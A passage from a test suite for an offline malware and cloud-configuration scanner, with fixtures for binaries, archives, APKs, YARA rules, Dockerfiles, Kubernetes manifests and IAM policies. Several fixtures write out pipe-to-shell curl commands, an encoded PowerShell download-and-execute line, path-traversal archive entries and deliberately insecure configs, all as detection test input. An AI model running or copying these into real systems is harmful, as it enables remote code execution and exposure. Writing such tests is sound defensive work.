    peInfo.sections[0].characteristics.includes("writable") &&
    peInfo.sections[0].characteristics.includes("executable"));
  check("mal: PE overlay + timestamp anomaly + unsigned",
    peInfo.overlayBytes > 4096 &&
    peInfo.timestampAnomaly.includes("future") && peInfo.signed === false);
  const peAnalysis = await analyzeMalwareFile("setup.exe", pe);
  check("mal: PE findings MAL-014/015/016/017",
    ["MAL-014", "MAL-015", "MAL-016", "MAL-017"]
      .every((id) => peAnalysis.findings.some((f) => f.id === id)));
  check("mal: malformed PE no crash",
    parsePeDetailed(new Uint8Array([0x4d, 0x5a, 1, 2, 3])) === null);

  // ELF fixture: PT_DYNAMIC with DT_NEEDED + relative RPATH, exec stack
  const elf = new Uint8Array(1024);
  const ev = new DataView(elf.buffer);
  elf.set([0x7f, 0x45, 0x4c, 0x46, 2, 1, 1], 0);
  ev.setUint16(16, 3, true); ev.setUint16(18, 62, true);
  ev.setBigUint64(32, 64n, true);
  ev.setUint16(52, 64, true); ev.setUint16(54, 56, true);
  ev.setUint16(56, 3, true); ev.setUint16(58, 64, true);
  const ph = (i, type, flags, off, vaddr, filesz) => {
    const o = 64 + i * 56;
    ev.setUint32(o, type, true); ev.setUint32(o + 4, flags, true);
    ev.setBigUint64(o + 8, BigInt(off), true);
    ev.setBigUint64(o + 16, BigInt(vaddr), true);
    ev.setBigUint64(o + 32, BigInt(filesz), true);
  };
  ph(0, 1, 5, 0, 0x400000, 1024);
  ph(1, 2, 6, 400, 0x400000 + 400, 5 * 16);
  ph(2, 0x6474e551, 7, 0, 0, 0);
  const strtabOff = 600;
  elf.set(enc.encode("\0libc.so.6\0./lib\0"), strtabOff);
  const dyn = (i, tag, val) => {
    ev.setBigInt64(400 + i * 16, BigInt(tag), true);
    ev.setBigUint64(400 + i * 16 + 8, BigInt(val), true);
  };
  dyn(0, 5, 0x400000 + strtabOff);
  dyn(1, 1, 1);
  dyn(2, 15, 11);
  dyn(3, 0, 0);
  const elfInfo = parseElfDetailed(elf);
  check("mal: ELF needed/rpath/exec-stack parsed",
    elfInfo.neededLibraries.includes("libc.so.6") &&
    elfInfo.rpath === "./lib" && elfInfo.executableStack === true);
  const elfAnalysis = await analyzeMalwareFile("tool", elf);
  check("mal: ELF findings MAL-019/020",
    elfAnalysis.findings.some((f) => f.id === "MAL-019") &&
    elfAnalysis.findings.some((f) => f.id === "MAL-020"));
  check("mal: malformed ELF no crash",
    parseElfDetailed(new Uint8Array([0x7f, 0x45, 0x4c, 0x46, 2])) === null);

  // Mach-O fixture
  const macho = new Uint8Array(512);
  const mv = new DataView(macho.buffer);
  macho.set([0xcf, 0xfa, 0xed, 0xfe], 0);
  mv.setUint32(4, 0x0100000c, true);
  mv.setUint32(16, 2, true);
  mv.setUint32(20, 56 + 16, true);
  mv.setUint32(32, 0xc, true); mv.setUint32(36, 56, true);
  mv.setUint32(40, 24, true);
  macho.set(enc.encode("/usr/lib/libSystem.B.dylib\0"), 32 + 24);
  mv.setUint32(88, 0x1d, true); mv.setUint32(92, 16, true);
  const machoInfo = parseMachO(macho);
  check("mal: Mach-O cpu/libs/signed parsed",
    machoInfo.cpu === "ARM64" && machoInfo.codeSigned === true &&
    machoInfo.linkedLibraries[0].includes("libSystem"));
  const machoUnsigned = new Uint8Array(macho);
  new DataView(machoUnsigned.buffer).setUint32(16, 1, true);
  const machoAnalysis = await analyzeMalwareFile("bin", machoUnsigned);
  check("mal: unsigned Mach-O MAL-031",
    machoAnalysis.findings.some((f) => f.id === "MAL-031"));

  // Archive: traversal, ratio, nesting
  const travZip = fxZip([
    { name: "../evil.sh", data: enc.encode("echo x") },
    { name: "ok.txt", data: enc.encode("hello") },
  ]);
  const travAnalysis = await analyzeMalwareFile("a.zip", travZip);
  check("mal: archive traversal MAL-004",
    travAnalysis.findings.some((f) => f.id === "MAL-004"));
  const bombZip = fxZip([
    { name: "big.bin", data: new Uint8Array(100), rawSize: 50_000_000 },
  ]);
  const bombAnalysis = await analyzeMalwareFile("b.zip", bombZip);
  check("mal: zip-bomb ratio MAL-005",
    bombAnalysis.findings.some((f) => f.id === "MAL-005"));
  const innerZip = fxZip([{ name: "x.txt", data: enc.encode("hi") }]);
  const midZip = fxZip([{ name: "inner.zip", data: innerZip }]);
  const outerZip = fxZip([{ name: "mid.zip", data: midZip }]);
  const deepArchive = await analyzeArchiveDeep(outerZip);
  check("mal: archive nesting depth tracked",
    deepArchive.depthReached >= 2 && deepArchive.nestedArchives.length === 1);
  const benignZip = await analyzeMalwareFile("docs.zip",
    fxZip([{ name: "readme.txt", data: enc.encode("hello docs") }]));
  check("mal: benign ZIP stays CLEAN",
    benignZip.classification.classification === "CLEAN");

  // APK: benign vs suspicious combination
  const benignManifest = fxAxml([
    { name: "manifest", attrs: [
      { name: "package", raw: "com.example.ok", type: 0x03, data: 0 }] },
    { name: "uses-permission", attrs: [
      { name: "name", raw: "android.permission.INTERNET", type: 0x03, data: 0 }] },
    { name: "application", attrs: [
      { name: "debuggable", type: 0x12, data: 0 }] },
    { name: "activity", attrs: [
      { name: "name", raw: ".Main", type: 0x03, data: 0 },
      { name: "exported", type: 0x12, data: 0xffffffff }] },
  ]);
  const benignApk = fxZip([
    { name: "AndroidManifest.xml", data: benignManifest },
    { name: "classes.dex", data: dex },
    { name: "META-INF/CERT.RSA", data: new Uint8Array(64) },
  ]);
  const benignApkAnalysis = await analyzeMalwareFile("ok.apk", benignApk);
  check("mal: benign signed APK stays CLEAN",
    benignApkAnalysis.format.format === "APK" &&
    benignApkAnalysis.classification.classification === "CLEAN");

  const perm = (name) => ({ name: "uses-permission", attrs: [
    { name: "name", raw: name, type: 0x03, data: 0 }] });
  const badManifest = fxAxml([
    { name: "manifest", attrs: [
      { name: "package", raw: "com.example.bad", type: 0x03, data: 0 }] },
    perm("android.permission.BIND_ACCESSIBILITY_SERVICE"),
    perm("android.permission.SYSTEM_ALERT_WINDOW"),
    perm("android.permission.READ_SMS"),
    perm("android.permission.SEND_SMS"),
    { name: "application", attrs: [
      { name: "debuggable", type: 0x12, data: 0 }] },
  ]);
  const badApkDex = new Uint8Array(1024);
  badApkDex.set(dex.subarray(0, 512), 0);
  badApkDex.set(enc.encode(
    "DexClassLoader Runtime;->exec ProcessBuilder AccessibilityService 185.220.101.4"),
    600);
  const badApk = fxZip([
    { name: "AndroidManifest.xml", data: badManifest },
    { name: "classes.dex", data: badApkDex },
  ]);
  const badApkAnalysis = await analyzeMalwareFile("bad.apk", badApk);
  check("mal: APK indicator combination findings",
    ["MAL-007", "MAL-008", "MAL-009", "MAL-012", "MAL-013", "MAL-035"]
      .every((id) => badApkAnalysis.findings.some((f) => f.id === id)));
  check("mal: APK strong correlated indicators reach MALICIOUS threshold",
    badApkAnalysis.classification.classification === "MALICIOUS" &&
    badApkAnalysis.classification.score >= 70);

  // Single permission never malware
  const onePermManifest = fxAxml([
    { name: "manifest", attrs: [
      { name: "package", raw: "com.example.one", type: 0x03, data: 0 }] },
    perm("android.permission.READ_SMS"),
    { name: "application", attrs: [
      { name: "debuggable", type: 0x12, data: 0 }] },
  ]);
  const onePermApk = await analyzeMalwareFile("one.apk", fxZip([
    { name: "AndroidManifest.xml", data: onePermManifest },
    { name: "classes.dex", data: dex },
    { name: "META-INF/CERT.RSA", data: new Uint8Array(64) },
  ]));
  check("mal: single high-risk permission is observation only",
    onePermApk.classification.classification === "CLEAN" &&
    onePermApk.observations.some((o) => o.includes("READ_SMS")));

  // Classification thresholds (unit)
  const mkFinding = (id, category, severity, confidence) => ({
    id, name: id, category, severity, confidence, evidence: "x",
    explanation: { bn: "x", en: "x" }, falsePositive: { bn: "x", en: "x" },
    remediation: { bn: "x", en: "x" }, verification: "POTENTIAL",
  });
  check("mal: single HIGH finding is SUSPICIOUS not MALICIOUS",
    classifyMalware([mkFinding("MAL-001", "a", "HIGH", 95)],
      { supported: true, complete: true, intelMatch: false })
      .classification === "SUSPICIOUS");
  check("mal: unsupported is UNKNOWN even with findings",
    classifyMalware([mkFinding("MAL-001", "a", "CRITICAL", 100)],
      { supported: false, complete: false, intelMatch: false })
      .classification === "UNKNOWN");
  check("mal: intel match is MALICIOUS",
    classifyMalware([], { supported: true, complete: true, intelMatch: true })
      .classification === "MALICIOUS");

  // Intel correlation: imported hash match vs unknown hash
  const malIntel = new IntelStore();
  malIntel.merge(parseDataset(JSON.stringify({
    source: "malware test fixture", dataVersion: "1",
    blockedHashes: [benign.sha256],
  }), "malware test fixture"), "malware test fixture");
  const intelHit = await analyzeMalwareFile("note.txt", benignText,
    { intelStore: malIntel });
  check("mal: imported intel hash match MAL-033 + MALICIOUS",
    intelHit.intel.status === "matched" &&
    intelHit.findings.some((f) => f.id === "MAL-033") &&
    intelHit.classification.classification === "MALICIOUS");
  const intelMiss = await analyzeMalwareFile("other.txt",
    enc.encode("different benign content"), { intelStore: malIntel });
  check("mal: unknown hash is not clean-hash claim",
    intelMiss.intel.status === "unknown-hash" &&
    intelMiss.classification.classification === "CLEAN");

  // Script indicators
  const scriptHits = analyzeScriptIndicators(
    "powershell -enc AAAA\nInvoke-Expression (New-Object Net.WebClient).DownloadString('https://x.invalid/a')\n");
  check("mal: script indicator categories with lines",
    scriptHits.some((h) => h.category === "dynamic-execution" && h.line === 2));

  // YARA-subset
  const exampleParsed = parseYaraSubset(EXAMPLE_YARA_RULES);
  check("mal: example YARA-subset rules parse",
    exampleParsed.errors.length === 0 && exampleParsed.rules.length === 2);
  const yaraData = enc.encode("xx URLDownloadToFile yy certutil -urlcache zz");
  const yaraMatches = scanYaraSubset(exampleParsed.rules, yaraData);
  check("mal: YARA-subset text+nocase match with offsets",
    yaraMatches.length === 1 &&
    yaraMatches[0].rule === "SafePhone_Suspicious_Downloader_Strings" &&
    yaraMatches[0].matchedStrings.length === 2);
  const hexRule = parseYaraSubset(
    'rule H { strings: $a = { 4D 5A ?? 90 } $b = "wide" wide condition: $a and $b }');
  const hexData = new Uint8Array([0x4d, 0x5a, 0xff, 0x90,
    0x77, 0, 0x69, 0, 0x64, 0, 0x65, 0]);
  check("mal: YARA-subset hex wildcard + wide match",
    scanYaraSubset(hexRule.rules, hexData).length === 1);
  const condRule = parseYaraSubset(
    'rule C { strings: $a = "aaa" $b = "bbb" $c = "ccc" condition: 2 of them and filesize < 1KB }');
  check("mal: YARA-subset N-of + filesize condition",
    scanYaraSubset(condRule.rules, enc.encode("aaa bbb")).length === 1 &&
    scanYaraSubset(condRule.rules, enc.encode("aaa")).length === 0);
  check("mal: YARA regex strings rejected as unsupported",
    parseYaraSubset('rule R { strings: $a = /evil.*/ condition: $a }')
      .errors.some((e) => e.includes("unsupported")));
  check("mal: YARA modules rejected as unsupported",
    parseYaraSubset('import "pe"\nrule R { condition: true }')
      .errors.some((e) => e.includes("unsupported")));
  check("mal: YARA undefined string reference rejected",
    parseYaraSubset('rule R { strings: $a = "x" condition: $b }')
      .errors.length > 0);
  const pack = exportYaraPack(EXAMPLE_YARA_RULES);
  check("mal: YARA pack export/import round-trip",
    importYaraPack(pack).rulesText === EXAMPLE_YARA_RULES);
  let packTamperThrew = false;
  try {
    importYaraPack(pack.replace("Downloader", "Tampered"));
  } catch { packTamperThrew = true; }
  check("mal: YARA pack tamper rejected", packTamperThrew);
  const yaraAnalysis = await analyzeMalwareFile("x.bin", yaraData,
    { yaraRulesText: EXAMPLE_YARA_RULES });
  check("mal: YARA match becomes MAL-034 finding",
    yaraAnalysis.yaraMatches.length === 1 &&
    yaraAnalysis.findings.some((f) => f.id === "MAL-034"));

  // Threat hunting store
  const hunt = new ThreatHuntStore();
  hunt.record(badApkAnalysis, "CASE-1");
  hunt.record(benignApkAnalysis);
  check("mal: hunt summary counts",
    hunt.summary().total === 2 && hunt.summary().MALICIOUS === 1 &&
    hunt.summary().CLEAN === 1);
  check("mal: IOC search by IP and hash",
    hunt.searchIoc("185.220.101.4").length === 1 &&
    hunt.searchIoc(badApkAnalysis.sha256.slice(0, 16)).length === 1 &&
    hunt.searchIoc("MAL-008").length === 1);
  const huntRoundTrip = ThreatHuntStore.deserialize(hunt.serialize());
  check("mal: hunt store serialize round-trip, no bytes stored",
    huntRoundTrip.investigations.length === 2 &&
    !hunt.serialize().includes("DexClassLoader"));
  check("mal: corrupted hunt storage does not crash",
    ThreatHuntStore.deserialize("{broken").investigations.length === 0);

  // Result/SOC/report shapes + privacy
  const malResult = malFindingsToResult(badApkAnalysis);
  check("mal: unified result schema",
    malResult.schemaVersion === "1.0.0" &&
    malResult.findings.every((f) => f.ruleId?.startsWith("MAL-")));
  const malSoc = malFindingsToSocEvents(badApkAnalysis);
  check("mal: SOC event shape valid",
    malSoc.length === badApkAnalysis.findings.length &&
    malSoc.every((e) => e.sourceModule === "malware-analysis" &&
      socValidateEventInput(e).ok));
  const malReport = JSON.stringify(malwareReportData(hunt, badApkAnalysis));
  check("mal: report has limitations + classification",
    malReport.includes("never executed") &&
    malwareReportMarkdown(hunt, badApkAnalysis).includes("MALICIOUS") &&
    MALWARE_LIMITATIONS.length >= 6);
  const malSrc = readFileSync(
    new URL("./src/malware.ts", import.meta.url), "utf8");
  check("mal: offline module makes no network calls",
    !/fetch\(|XMLHttpRequest|WebSocket|navigator\.sendBeacon/.test(malSrc));
  check("mal: no execution APIs in module",
    !/(^|[^A-Za-z])eval\(|new Function\(|node:child_process/.test(malSrc));
}

/* ---- Phase 29: Cloud, Container & Kubernetes Security ---- */
{
  const cids = (a) => a.findings.map((f) => f.id);
  const has = (a, id) => cids(a).includes(id);

  // YAML subset parser
  const yamlDocs = parseYamlDocuments(
    "a: 1\nb: [x, y]\nc: {d: true, e: nginx:1.25}\n---\n- name: first\n  port: 80\n- name: second\n");
  check("cloud: yaml multi-doc + flow + plain colon scalar",
    yamlDocs.length === 2 && yamlDocs[0].a === 1
    && yamlDocs[0].b[1] === "y" && yamlDocs[0].c.e === "nginx:1.25"
    && yamlDocs[1][0].name === "first" && yamlDocs[1][1].name === "second");
  const k8sStyle = parseYamlDocuments(
    "containers:\n- name: app\n  image: nginx:1.25\n");
  check("cloud: yaml sequence at key indent (k8s style)",
    k8sStyle[0].containers[0].image === "nginx:1.25");
  // Phase 56: anchors/aliases/merge keys are supported (bounded).
  const anchored = parseYamlDocuments(
    "base: &b\n  image: nginx:1.25\n  replicas: 2\n"
    + "svc:\n  <<: *b\n  replicas: 3\n");
  check("cloud: yaml anchors/aliases/merge keys (Phase 56)",
    anchored[0].svc.image === "nginx:1.25"
    && anchored[0].svc.replicas === 3);
  throws("cloud: yaml alias expansion bomb rejected (Phase 56)",
    () => parseYamlDocuments(
      "a: &a [\"x\",\"x\",\"x\",\"x\",\"x\",\"x\",\"x\",\"x\",\"x\"]\n"
      + "b: &b [*a,*a,*a,*a,*a,*a,*a,*a,*a]\n"
      + "c: &c [*b,*b,*b,*b,*b,*b,*b,*b,*b]\n"
      + "d: &d [*c,*c,*c,*c,*c,*c,*c,*c,*c]\n"
      + "e: [*d,*d,*d,*d,*d,*d,*d,*d,*d]\n"));
  throws("cloud: yaml tabs rejected",
    () => parseYamlDocuments("a:\n\tb: 1\n"));

  // Dockerfile
  const dfBad = analyzeCloudText("Dockerfile", [
    "FROM node",
    "ENV API_KEY=supersecretvalue123",
    "RUN curl https://example.com/i.sh | sh && chmod 777 /app",
    "ADD https://example.com/tool.tar.gz /opt/",
    "EXPOSE 22",
  ].join("\n"));
  check("cloud: dockerfile insecure findings",
    dfBad.format === "dockerfile" && has(dfBad, "CLD-DKR-003")
    && has(dfBad, "CLD-DKR-005") && has(dfBad, "CLD-DKR-006")
    && has(dfBad, "CLD-DKR-008") && has(dfBad, "CLD-DKR-001")
    && has(dfBad, "CLD-DKR-012"));
  check("cloud: dockerfile secret value never in output",
    !JSON.stringify(dfBad).includes("supersecretvalue123"));
  const dfGood = analyzeCloudText("Dockerfile", [
    "FROM node:20.11.0@sha256:aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa AS build",
    "WORKDIR /app",
    "COPY package.json .",
    "FROM node:20.11.0@sha256:aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa",
    "USER node",
    "HEALTHCHECK CMD node -e \"process.exit(0)\"",
    "CMD [\"node\", \"server.js\"]",
  ].join("\n"));
  check("cloud: dockerfile secure fixture has no findings",
    dfGood.findings.length === 0);
  check("cloud: dockerfile stages parsed",
    parseDockerfile("FROM a:1 AS build\nFROM build\nUSER app\n")
      .length === 2
    && parseImageRef("nginx").pinned === false
    && parseImageRef("nginx:1.25").pinned === true
    && parseImageRef("reg.example.com:5000/app@sha256:abc").name
      === "reg.example.com:5000/app");

  // Compose
  const composeBad = analyzeCloudText("docker-compose.yml", `
services:
  app:
    image: myapp:latest
    privileged: true
    network_mode: host
    cap_add: [SYS_ADMIN]
    volumes:
      - /var/run/docker.sock:/var/run/docker.sock
    environment:
      DB_PASSWORD: hunter2secret
    ports:
      - "3306:3306"
`);
  check("cloud: compose insecure findings",
    composeBad.format === "docker-compose" && has(composeBad, "CLD-DKR-101")
    && has(composeBad, "CLD-DKR-102") && has(composeBad, "CLD-DKR-104")
    && has(composeBad, "CLD-DKR-105") && has(composeBad, "CLD-DKR-107")
    && has(composeBad, "CLD-DKR-108") && has(composeBad, "CLD-DKR-109"));
  check("cloud: compose secret redacted",
    !JSON.stringify(composeBad).includes("hunter2secret"));
  const composeGood = analyzeCloudText("docker-compose.yml", `
services:
  app:
    image: myapp:1.4.2
    user: "1000:1000"
    read_only: true
    cap_drop: [ALL]
    ports:
      - "127.0.0.1:8080:8080"
`);
  check("cloud: compose secure fixture clean",
    composeGood.findings.length === 0);

  // Kubernetes + RBAC
  const k8sBad = analyzeCloudText("deploy.yaml", `
apiVersion: apps/v1
kind: Deployment
metadata: {name: web, namespace: prod}
spec:
  template:
    spec:
      hostNetwork: true
      serviceAccountName: app
      containers:
      - name: app
        image: nginx:latest
        securityContext: {privileged: true, runAsUser: 0, allowPrivilegeEscalation: true}
        env:
        - name: DB_PASSWORD
          value: hunter2secret
---
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata: {name: wide}
rules:
- apiGroups: [""]
  resources: [secrets, pods/exec]
  verbs: [get, list, create, escalate]
---
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRoleBinding
metadata: {name: bind}
roleRef: {kind: ClusterRole, name: cluster-admin}
subjects:
- kind: ServiceAccount
  name: app
  namespace: prod
---
apiVersion: v1
kind: Service
metadata: {name: web, namespace: prod}
spec: {type: NodePort}
`);
  check("cloud: k8s insecure findings",
    k8sBad.format === "kubernetes" && has(k8sBad, "CLD-K8S-001")
    && has(k8sBad, "CLD-K8S-002") && has(k8sBad, "CLD-K8S-003")
    && has(k8sBad, "CLD-K8S-004") && has(k8sBad, "CLD-K8S-008")
    && has(k8sBad, "CLD-K8S-010") && has(k8sBad, "CLD-K8S-011")
    && has(k8sBad, "CLD-K8S-013") && has(k8sBad, "CLD-K8S-014"));
  check("cloud: rbac findings",
    has(k8sBad, "CLD-RBAC-002") && has(k8sBad, "CLD-RBAC-003")
    && has(k8sBad, "CLD-RBAC-004") && has(k8sBad, "CLD-RBAC-005"));
  check("cloud: k8s secret redacted + inventory real",
    !JSON.stringify(k8sBad).includes("hunter2secret")
    && k8sBad.inventory.some((i) => i.includes("Deployment prod/web")));
  const k8sGood = analyzeCloudText("deploy.yaml", `
apiVersion: apps/v1
kind: Deployment
metadata: {name: web, namespace: prod}
spec:
  template:
    spec:
      automountServiceAccountToken: false
      securityContext:
        runAsNonRoot: true
        seccompProfile: {type: RuntimeDefault}
      containers:
      - name: app
        image: nginx:1.25.3
        securityContext:
          privileged: false
          allowPrivilegeEscalation: false
          readOnlyRootFilesystem: true
          capabilities: {drop: [ALL]}
        resources:
          limits: {cpu: "500m", memory: "256Mi"}
---
apiVersion: networking.k8s.io/v1
kind: NetworkPolicy
metadata: {name: default-deny, namespace: prod}
spec:
  podSelector: {}
  policyTypes: [Ingress, Egress]
`);
  check("cloud: k8s secure fixture clean",
    k8sGood.findings.length === 0);

  // Terraform
  const tfBad = analyzeCloudText("main.tf", `
resource "aws_security_group" "web" {
  ingress {
    from_port = 22
    to_port = 22
    cidr_blocks = ["0.0.0.0/0"]
  }
}
resource "aws_db_instance" "db" {
  publicly_accessible = true
  storage_encrypted = false
}
resource "aws_instance" "app" {
  ami = "ami-123"
}
resource "aws_s3_bucket" "data" {
  acl = "public-read"
}
`);
  check("cloud: terraform insecure findings",
    tfBad.format === "terraform" && has(tfBad, "CLD-NET-001")
    && has(tfBad, "CLD-NET-003") && has(tfBad, "CLD-STO-002")
    && has(tfBad, "CLD-STO-001") && has(tfBad, "CLD-IAC-006")
    && parseTerraform('resource "a" "b" { x = "}" }').length === 1);
  const tfGood = analyzeCloudText("main.tf", `
resource "aws_db_instance" "db" {
  publicly_accessible = false
  storage_encrypted = true
}
resource "aws_instance" "app" {
  metadata_options {
    http_tokens = "required"
  }
}
`);
  check("cloud: terraform secure fixture clean",
    tfGood.findings.length === 0);

  // CloudFormation + IAM
  const cfn = analyzeCloudText("template.json", JSON.stringify({
    AWSTemplateFormatVersion: "2010-09-09",
    Parameters: { DbPassword: { Type: "String", Default: "hunter2secret" } },
    Resources: {
      Bucket: { Type: "AWS::S3::Bucket",
        Properties: { AccessControl: "PublicRead" } },
      Sg: { Type: "AWS::EC2::SecurityGroup", Properties: {
        SecurityGroupIngress: [{ CidrIp: "0.0.0.0/0",
          FromPort: 3389, ToPort: 3389 }] } },
    },
  }));
  check("cloud: cloudformation findings",
    cfn.format === "cloudformation" && has(cfn, "CLD-STO-001")
    && has(cfn, "CLD-NET-001") && has(cfn, "CLD-IAC-010")
    && !JSON.stringify(cfn).includes("hunter2secret"));
  const iamBad = analyzeCloudText("policy.json", JSON.stringify({
    Version: "2012-10-17",
    Statement: [
      { Effect: "Allow", Action: "*", Resource: "*" },
      { Effect: "Allow", Action: ["s3:*", "iam:PassRole"], Resource: "*" },
      { Effect: "Allow", Principal: { AWS: "*" },
        Action: "sts:AssumeRole", Resource: "*" },
    ],
  }));
  check("cloud: iam policy findings",
    iamBad.format === "iam-policy" && has(iamBad, "CLD-IAM-001")
    && has(iamBad, "CLD-IAM-002") && has(iamBad, "CLD-IAM-003")
    && has(iamBad, "CLD-IAM-007"));
  const iamGood = analyzeCloudText("policy.json", JSON.stringify({
    Version: "2012-10-17",
    Statement: [{ Effect: "Allow", Action: ["s3:GetObject"],
      Resource: "arn:aws:s3:::my-bucket/*",
      Condition: { Bool: { "aws:MultiFactorAuthPresent": "true" } } }],
  }));
  check("cloud: iam scoped policy clean", iamGood.findings.length === 0);
  const cloudJson = analyzeCloudText("export.json", JSON.stringify({
    database: { PubliclyAccessible: true, StorageEncrypted: false },
    bucket: { acl: "public-read" },
  }));
  check("cloud: generic cloud json findings + NOT_ASSESSED honesty",
    has(cloudJson, "CLD-NET-003") && has(cloudJson, "CLD-STO-001")
    && cloudJson.notAssessed.length > 0);

  // Helm / Ansible / CI
  const helm = analyzeCloudText("values.yaml",
    "securityContext:\n  privileged: true\n  runAsUser: 0\n");
  check("cloud: helm values indicators",
    helm.format === "helm-values" && has(helm, "CLD-IAC-008")
    && helm.notes.some((n) => n.includes("not rendered")));
  const ansible = analyzeCloudText("playbook.yml", [
    "- hosts: all",
    "  tasks:",
    "    - name: install",
    "      shell: curl https://example.com/i.sh | sh",
    "    - name: fetch",
    "      uri: {url: https://example.com, validate_certs: no}",
  ].join("\n"));
  check("cloud: ansible indicators",
    ansible.format === "ansible" && has(ansible, "CLD-IAC-009"));
  const gitlab = analyzeCloudText(".gitlab-ci.yml",
    "image: docker:latest\nservices: [docker:dind]\nvariables:\n  DEPLOY_TOKEN: supersecretvalue123\n");
  check("cloud: gitlab ci findings",
    gitlab.format === "gitlab-ci" && has(gitlab, "CLD-CICD-001")
    && has(gitlab, "CLD-CICD-005")
    && !JSON.stringify(gitlab).includes("supersecretvalue123"));
  const jenkins = analyzeCloudText("Jenkinsfile",
    "pipeline { agent any\n stages { stage('x') { steps { sh 'curl https://e.example/i | sh' } } } }");
  check("cloud: jenkinsfile findings",
    jenkins.format === "jenkinsfile" && has(jenkins, "CLD-CICD-003")
    && has(jenkins, "CLD-CICD-004"));
  const gh = analyzeCloudText(".github/workflows/ci.yml",
    "name: ci\non: push\npermissions: write-all\njobs:\n  build:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@v4\n");
  check("cloud: github workflow reuses CICD rules",
    gh.format === "github-actions"
    && gh.findings.some((f) => f.id.startsWith("CICD-")));

  // Secrets
  const secretHits = scanSecrets(
    "key = AKIAIOSFODNN7EXAMPLE\npassword = hunter2secret\n");
  check("cloud: secret scanner labels without values",
    secretHits.length >= 2
    && !JSON.stringify(secretHits).includes("hunter2secret")
    && !JSON.stringify(secretHits).includes("AKIAIOSFODNN7EXAMPLE"));

  // Image archive (docker save tar built in-test, never executed)
  const tarEntry = (path, content) => {
    const data = new TextEncoder().encode(content);
    const header = new Uint8Array(512);
    const put = (off, s) => header.set(new TextEncoder().encode(s), off);
    put(0, path);
    put(100, "0000644\0");
    put(124, data.length.toString(8).padStart(11, "0") + "\0");
    put(156, "0");
    put(257, "ustar\0");
    const padded = new Uint8Array(Math.ceil(data.length / 512) * 512);
    padded.set(data);
    return [header, padded];
  };
  const layerContent = "fake-layer-tar-content";
  const layerDigest = sha256Bytes(new TextEncoder().encode(layerContent));
  const imageConfig = JSON.stringify({
    config: {
      User: "",
      Env: ["PATH=/usr/bin", "API_KEY=supersecretvalue123"],
      ExposedPorts: { "22/tcp": {} },
    },
    rootfs: { type: "layers", diff_ids: [`sha256:${layerDigest}`] },
    history: [{ created_by: "RUN export TOKEN=supersecretvalue123" }],
  });
  const configDigest = sha256Bytes(new TextEncoder().encode(imageConfig));
  const manifest = JSON.stringify([{
    Config: `${configDigest}.json`,
    RepoTags: ["myapp:latest"],
    Layers: ["layer1/layer.tar"],
  }]);
  const tarParts = [
    ...tarEntry("manifest.json", manifest),
    ...tarEntry(`${configDigest}.json`, imageConfig),
    ...tarEntry("layer1/layer.tar", layerContent),
    ...tarEntry("../evil.txt", "x"),
    new Uint8Array(1024),
  ];
  const tarData = new Uint8Array(
    tarParts.reduce((n, p) => n + p.length, 0));
  let tarOff = 0;
  for (const part of tarParts) { tarData.set(part, tarOff); tarOff += part.length; }
  const image = analyzeImageArchive("image.tar", tarData);
  check("cloud: image archive findings (root/env/port/history/traversal)",
    image.format === "container-image" && has(image, "CLD-IMG-001")
    && has(image, "CLD-IMG-002") && has(image, "CLD-IMG-003")
    && has(image, "CLD-IMG-006") && has(image, "CLD-IMG-009")
    && has(image, "CLD-IMG-010"));
  check("cloud: image digest verified, no mismatch finding",
    !has(image, "CLD-IMG-004") && !has(image, "CLD-IMG-005")
    && parseTar(tarData).entries.length === 4);
  check("cloud: image secret redacted",
    !JSON.stringify(image).includes("supersecretvalue123"));
  const tamperedManifest = JSON.stringify([{
    Config: `${"0".repeat(64)}.json`,
    RepoTags: ["myapp:1.0.0"],
    Layers: ["layer1/layer.tar"],
  }]);
  const tamperedParts = [
    ...tarEntry("manifest.json", tamperedManifest),
    ...tarEntry(`${"0".repeat(64)}.json`, imageConfig),
    ...tarEntry("layer1/layer.tar", "different-layer-content"),
    new Uint8Array(1024),
  ];
  const tamperedData = new Uint8Array(
    tamperedParts.reduce((n, p) => n + p.length, 0));
  let tOff = 0;
  for (const part of tamperedParts) {
    tamperedData.set(part, tOff); tOff += part.length;
  }
  const tampered = analyzeImageArchive("image.tar", tamperedData);
  check("cloud: image config+layer digest mismatch detected",
    has(tampered, "CLD-IMG-004") && has(tampered, "CLD-IMG-005"));
  check("cloud: malformed tar does not crash",
    analyzeImageArchive("x.tar", new Uint8Array([1, 2, 3])).format
      === "container-image");

  // SBOM + intel correlation
  const sbomText = JSON.stringify({
    bomFormat: "CycloneDX", specVersion: "1.5",
    components: [
      { type: "library", name: "log4j-core", group: "org.apache.logging.log4j",
        version: "2.14.1",
        purl: "pkg:maven/org.apache.logging.log4j/log4j-core@2.14.1",
        licenses: [{ license: { id: "Apache-2.0" } }] },
      { type: "library", name: "left-pad", version: "",
        purl: "pkg:npm/left-pad" },
    ],
  });
  const sbomNoIntel = analyzeImageSbom("sbom.json", sbomText, new IntelStore());
  check("cloud: sbom without intel is NOT_ASSESSED, no invented CVE",
    sbomNoIntel.notAssessed.some((n) => n.includes("intel"))
    && !has(sbomNoIntel, "CLD-VULN-001") && has(sbomNoIntel, "CLD-VULN-004"));
  const cloudIntel = new IntelStore();
  cloudIntel.merge(parseDataset(osvLog4j, "OSV fixture"), "OSV fixture");
  const sbomIntel = analyzeImageSbom("sbom.json", sbomText, cloudIntel);
  check("cloud: sbom confirmed vuln match with dataset provenance",
    has(sbomIntel, "CLD-VULN-001")
    && sbomIntel.findings.some((f) => f.id === "CLD-VULN-001"
      && f.evidence.includes("CVE-2021-44228") === false
      && f.evidence.includes("OSV fixture")));

  // Detection, malformed, limits, store, reports, privacy
  check("cloud: format detection",
    detectCloudFormat("Dockerfile", "FROM x:1") === "dockerfile"
    && detectCloudFormat("main.tf", "") === "terraform"
    && detectCloudFormat("x.yaml", "apiVersion: v1\nkind: Pod")
      === "kubernetes");
  const malformed = analyzeCloudText("deploy.yaml",
    "apiVersion: v1\nkind: Pod\nmetadata: [unclosed\n");
  check("cloud: malformed yaml does not crash, NOT_ASSESSED",
    malformed.format === "kubernetes"
    && malformed.notAssessed.length > 0);
  const oversized = analyzeCloudText("big.yaml", "x".repeat(5 * 1024 * 1024));
  check("cloud: oversized input rejected with NOT_ASSESSED",
